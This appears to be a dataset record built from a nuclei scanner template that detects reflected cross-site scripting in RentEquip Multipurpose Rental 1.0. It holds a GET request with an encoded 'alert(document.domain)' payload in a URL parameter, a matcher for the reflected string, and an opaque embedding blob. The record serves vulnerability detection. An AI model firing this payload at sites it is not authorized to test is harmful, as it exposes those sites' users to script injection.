# Slot: 3edb60abc2e9edfa
## Domain
security/nuclei/medium

## Invariant
RentEquip Multipurpose Rental 1.0 - Cross Site Scripting

## Context
tags: xss, unauth, vuln
cwe: 
provenance: nuclei-templates/http/vulnerabilities/other/rentequip-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/shop/products?category=cordless-tools&min=1026553%3balert(document.domain)%2f%2f772']

## Gate
- dsl part=body values=['status_code == 200', 'contains(body, "rentequip") && contains(body, "1026553;alert(document.domain)//772")', 'contains(content_type, "text/html")'] cond=and

## Embedding
7uv/9w/4/f/4DAD3ChAa9vkQ/wkb/wDo//8D6/vQAvf8/xQP+/v/Fw0G9/z27f0IBAca/foIBvcHEPUIAwrZGRAN8+4AAggK6xkVDQ73APz78fUI9AcGCBII+PcX/+P/BBDuf/0K/fED9vfp/AkA8xbv9u/3BRL++/ELBP3+ARP2C/kIAAD3BgMDEPYH/v7wBAj/EPf39x337PMIBv39+gP2+hz61vsO+Pfz8fvxBPb1FAAL6PXjGw37/AkFAe3y8voGFfoHCOYpEvwD7QUIARUJAAryAfr/CQogC+T895T38Qb48gH1+AgqCfb/+/wL7vgG+vYR9hL9LwwH/AIHB+IICgIMEwLz/ADiBffwDAAJCwUBDBAJ9vwCARwE//AG6/3qCvb1HAcD7gfxAvwJDwP5+Aoi8gYh/Pb29gIN+qXyCQjt+QXm9AYHEwEGBwUS/PP7BQg/CQMN9BMEAfnuDvnvDgT9CAPk+AEAAPoXBxH78Qvy+xUFAvEC+AgCCfrq

## Metadata
- source: marked
- severity: medium
